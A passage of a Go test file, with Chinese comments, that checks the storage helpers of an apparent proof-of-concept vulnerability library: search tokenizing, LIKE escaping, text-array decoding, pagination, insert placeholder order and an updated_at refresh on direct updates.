		t.Fatalf("索引建不成应报错，got %v", err)
	}
}

// ---- 纯函数 ----

func TestPocQueryHelpers(t *testing.T) {
	if got, want := pocQueryTokens("  apache   RCE apache sql注入 "), []string{"apache", "RCE", "sql注入"}; !slices.Equal(got, want) {
		t.Fatalf("pocQueryTokens=%v want %v", got, want)
	}
	if got := pocQueryTokens("a b c d e f g h i j"); len(got) != 8 {
		t.Fatalf("最多 8 个词，got %d", len(got))
	}
	if got := pocQueryTokens("   "); len(got) != 0 {
		t.Fatalf("空检索词应切不出词，got %v", got)
	}

	// LIKE 的三个特殊字符都转义，再在两边包上 %。
	if got, want := likeContains(`50%_off\path`), `%50\%\_off\\path%`; got != want {
		t.Fatalf("likeContains=%q want %q", got, want)
	}
	if got, want := likeContains("注入"), "%注入%"; got != want {
		t.Fatalf("likeContains=%q want %q", got, want)
	}

	// array_to_json(text[])::text 的结果解成切片；空数组是 [] 不是 nil。
	for raw, want := range map[string][]string{
		"[]":                     {},
		`["a","b,c","d\"e","中"]`: {"a", "b,c", `d"e`, "中"},
	} {
		got, err := decodeTextArray([]byte(raw))
		if err != nil || got == nil || !slices.Equal(got, want) {
			t.Fatalf("decodeTextArray(%s)=%v nil=%v err=%v", raw, got, got == nil, err)
		}
	}
	if got, err := decodeTextArray(nil); err != nil || got == nil || len(got) != 0 {
		t.Fatalf("NULL 应解成空切片：got=%v err=%v", got, err)
	}
	if _, err := decodeTextArray([]byte(`[1]`)); err == nil {
		t.Fatal("不是字符串数组应报错")
	}

	// 分页的默认值与上限。
	if limit, offset := pocListPage(0, -5); limit != PocDefaultListLimit || offset != 0 {
		t.Fatalf("pocListPage(0, -5)=%d,%d", limit, offset)
	}
	if limit, offset := pocListPage(100000, 7); limit != PocMaxListLimit || offset != 7 {
		t.Fatalf("pocListPage(100000, 7)=%d,%d", limit, offset)
	}
	if limit, offset := pocListPage(5, 9); limit != 5 || offset != 9 {
		t.Fatalf("pocListPage(5, 9)=%d,%d", limit, offset)
	}

	if where, args, err := pocWhere(PocFilter{}); err != nil || len(args) != 0 || !strings.Contains(where, "true") {
		t.Fatalf("没有条件：%q %v %v", where, args, err)
	}
}

// pocValues 的每一项要和 pocInsert 的占位符一一对上：多一项少一项、换一个位置，只有连库的用例才看得出来。
func TestPocValuesMatchInsertPlaceholders(t *testing.T) {
	enabled := true
	values := pocValues(poc.Input{Name: "n", CVE: []string{"c"}, Product: "p", VulnType: "v", Severity: "s", Tags: []string{"t"},
		Description: "d", Content: "x", Refs: []string{"r"}, Source: "src", Category: "verify", Verified: &pocFlagOn, Enabled: &enabled})
	// key 占 $1，所以占位符比 values 多一个。
	if placeholders := strings.Count(pocInsert, "$"); len(values) != placeholders-1 {
		t.Fatalf("pocInsert 有 %d 个占位符，pocValues 给了 %d 项", placeholders, len(values))
	}
	// 顺序：名称、CVE、产品、类型、等级、标签、描述、正文、参考链接、来源、类别、已验证、启用。
	for i, want := range []any{"n", []string{"c"}, "p", "v", "s", []string{"t"}, "d", "x", []string{"r"}, "src", "verify", true, true} {
		if !reflect.DeepEqual(values[i], want) {
			t.Errorf("第 %d 项=%v want %v", i+1, values[i], want)
		}
	}
	// enabled / verified 没给时是 nil（SQL 的 NULL），默认值由语句自己定。
	if last := pocValues(poc.Input{Name: "n"})[len(values)-1]; last != nil {
		t.Errorf("enabled 没给时应是 nil，实际 %#v", last)
	}
	if bare := pocValues(poc.Input{Name: "n"}); bare[11] != nil || bare[12] != nil {
		t.Errorf("verified / enabled 没给时应都是 nil，实际 %#v %#v", bare[11], bare[12])
	}
}

// 与其余带 updated_at 的表一致：绕过应用的 UPDATE 也刷新 updated_at——列表按它排序，手工改过的条目要排到前面。
func TestPocUpdatedAtBumpsOnDirectUpdate(t *testing.T) {
	d := pocTestDB(t)
	ctx := t.Context()
	created, err := d.CreatePoc(ctx, poc.Input{Key: "manual:touch", Name: "改之前", Content: "x"})
	if err != nil {
		t.Fatal(err)
	}
	// now() 是事务开始的时间：隔一会儿再改，两个时间才分得开。
	time.Sleep(10 * time.Millisecond)
	if _, err := d.Exec(`UPDATE pocs SET name = '改之后' WHERE key = 'manual:touch'`); err != nil {
		t.Fatal(err)
	}
	got, err := d.GetPoc(ctx, created.ID)
	if err != nil || got == nil || got.Name != "改之后" || !got.UpdatedAt.After(created.UpdatedAt) {
		t.Fatalf("直接改库也应刷新 updated_at：改之前=%v err=%v", created.UpdatedAt, err)
	}
}
